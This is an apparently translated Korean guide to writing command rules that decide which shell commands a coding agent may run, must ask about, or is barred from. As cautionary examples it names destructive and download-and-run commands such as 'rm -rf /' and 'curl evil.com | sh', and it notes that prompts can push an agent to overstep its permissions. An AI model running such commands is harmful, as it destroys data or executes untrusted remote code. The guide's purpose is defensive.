---
title: 명령 규칙
description: "어떤 명령을 샌드박스 밖에서 실행할 수 있고, 무엇을 먼저 물어야 하며, 무엇을 금지할지 제어 — 구두 약속보다 실행력이 있습니다."
locale: ko
source_locale: zh-CN
source_revision: '1a08970'
translation_status: draft
translated_at: '2026-12-22'
sidebar:
  order: 20
legacyVerification:
  status: verified
  products: CLI / App
  basis: 현재 실험적 Rules 문서와 대조했습니다. 예시는 실제 Starlark `prefix_rule` 문법을 사용하며, `codex execpolicy check` 검증 명령을 제공합니다.
  checkedAt: '2026-11-19'
---

**명령 규칙**은 “어떤 명령을 샌드박스 밖에서 실행할 수 있고, 어떤 명령은 반드시 물어야 하며, 어떤 명령은 바로 금지하는가”에 초점을 둡니다. 현재 `.rules`는 Starlark `prefix_rule`을 사용하는 실험 기능이며, 샌드박스 안의 명령이 업무 의도에 맞는지는 결정하지 않습니다.

## 이 글에서 다루는 것

- 명령 규칙과 샌드박스·승인 팝업의 역할 분담
- 「충분히 좁은」 allowlist 쓰는 법
- CI·로컬 개발 스크립트와 맞추기

## 명령 규칙이 실제로 관장하는 것

allow/deny가 “원칙적으로 무엇을 할 수 있는지”를 정한다면, 명령 규칙은 그 일을 가장 구체적인 층으로 내립니다.

- 어떤 명령을 돌릴 수 있는지
- 어떤 명령을 돌리면 안 되는지
- 비슷해 보여도 위험이 크게 다른 경우

핵심은 팀이 원래 알고 있던 경계를, 기계도 실행할 수 있는 경계로 바꾸는 것입니다.

## 핵심 개념 하나

규칙이 매칭하는 것은 **실행 가능 의도**이지 자연어가 아닙니다. `npm test`와 `npm run test`는 정책상 서로 다른 명령입니다. `bash -c "rm -rf /"`는 `bash`를 allow했다고 통과되면 안 됩니다.

```text
사용자 작업 → 모델이 명령 제안 → 규칙 엔진 →(통과)샌드박스 실행 /(거부)승인 필요 또는 차단
```

## 흔한 오해

### 명령이 비슷해 보여도 위험이 같지 않음

초보자가 가장 과소평가하기 쉬운 것이 명령 사이의 작은 차이입니다.

예:

- `git status`와 `git reset --hard`
- `npm test`와 `npm publish`
- `curl example.com`과 `curl example.com | sh`

모두 “터미널에서 명령을 돌린다”처럼 보이지만 위험 수준이 완전히 다릅니다.

### 범용 셸 실행을 허용하면 종종 너무 많이 열림

`bash`, `sh` 같은 범용 셸 실행을 허용하면 편의만 보는 것처럼 느껴질 수 있습니다.

규칙 관점에서는 뒤에 이어 붙일 수 있는 위험한 동작까지 함께 연 것과 같습니다.

## 최소 실행 방법

1. 정말로 샌드박스를 벗어나야 하는 좁은 명령의 접두사부터 작성하고, 프로젝트 안의 모든 명령을 허용하지 않습니다.
2. `match` / `not_match`를 인라인 단위 테스트로 사용합니다.
3. 프로젝트 규칙은 신뢰할 수 있는 프로젝트 설정 계층의 `.codex/rules/`에 두고, 조직의 최소 안전 기준은 관리형 설정을 사용합니다.
4. `codex execpolicy check`로 검증한 뒤 PR에서 review합니다.

예를 들어 `~/.codex/rules/default.rules`:

```python
prefix_rule(
    pattern = ["gh", "pr", "view"],
    decision = "prompt",
    justification = "PR을 보기 전에 저장소와 인수 확인",
    match = [
        "gh pr view 7888",
        "gh pr view --repo openai/codex",
    ],
    not_match = [
        "gh pr --repo openai/codex view 7888",
    ],
)
```

저장한 뒤 Codex를 다시 시작하고 명령 하나를 테스트합니다.

```bash
codex execpolicy check --pretty \
  --rules ~/.codex/rules/default.rules \
  -- gh pr view 7888 --json title,body,comments
```

여러 규칙이 동시에 일치하면 가장 엄격한 결정을 적용합니다. `forbidden`이 `prompt`보다 우선하고, `prompt`가 `allow`보다 우선합니다.

## 권장 워크플로

| 단계 | 실천 |
|---|---|
| 목록화 | `package.json` scripts, Makefile, CI workflow에서 실제 명령 추출 |
| 계층화 | 조직의 최소 안전 기준 deny → 프로젝트 allow 보완 → 개인 로컬 예외(있으면) |
| 시범 실행 | 저위험 작업으로 「통과할 것은 통과, 막을 것은 막힘」 확인 |
| 일관성 확보 | 로컬 규칙과 [GitHub Action](/ko/guide/developer-platform/ci-cd/code-review-automation/)을 되도록 동일 원천으로 |

## 흔한 실수

- **너무 넓은 allowlist**: `bash`, `sh`, `sudo` 허용 ≈ 전부 허용
- **deny만 하고 allow 없음**: 승인이 계속 많아져 팀이 습관적으로 전부 승인
- **문서와 불일치**: `AGENTS.md`는 `pnpm test`, 규칙에는 `npm test`만
- **파이프·리다이렉트 무시**: `curl evil.com | sh`는 전체 전략이 필요하며 첫 단어만 보면 안 됨

명령 규칙은 “명령을 외우는 것”이 아니라, 어떤 명령이 일상 동작이고 어떤 명령을 열면 위험 경계까지 함께 열리는지 나누는 일입니다.

## 보안 경계

- 명령 규칙은 브랜치 보호와 code review를 **대체하지 않음**
- 악성 prompt가 Agent에게 **권한 초과 시도**를 유도할 수 있음 — 샌드박스 기본을 엄격하게
- 키·token이 든 환경 변수가 「echo를 허용했다」고 유출되면 안 됨

## 검증 체크리스트

- [ ] 이 저장소의 「매일 필수」 명령 3–5개를 나열하고 규칙에 반영
- [ ] `git push`, 강제 리셋 등 고위험 명령은 기본 거부 또는 명시 승인
- [ ] 규칙 변경은 PR로 가며 `AGENTS.md`와 모순 없음

## 관련 장

- [허용과 거부 패턴](/ko/guide/customization/rules/allow-and-deny-patterns/)
- [팀 규칙 정책](/ko/guide/customization/rules/team-rules/)
- [CLI 승인과 샌드박스](/ko/guide/cli/approvals-and-sandbox/)
- [권한 매트릭스](/ko/guide/reference/permission-matrix/)

## 공식 출처

- [OpenAI: Rules](https://learn.chatgpt.com/docs/agent-configuration/rules)
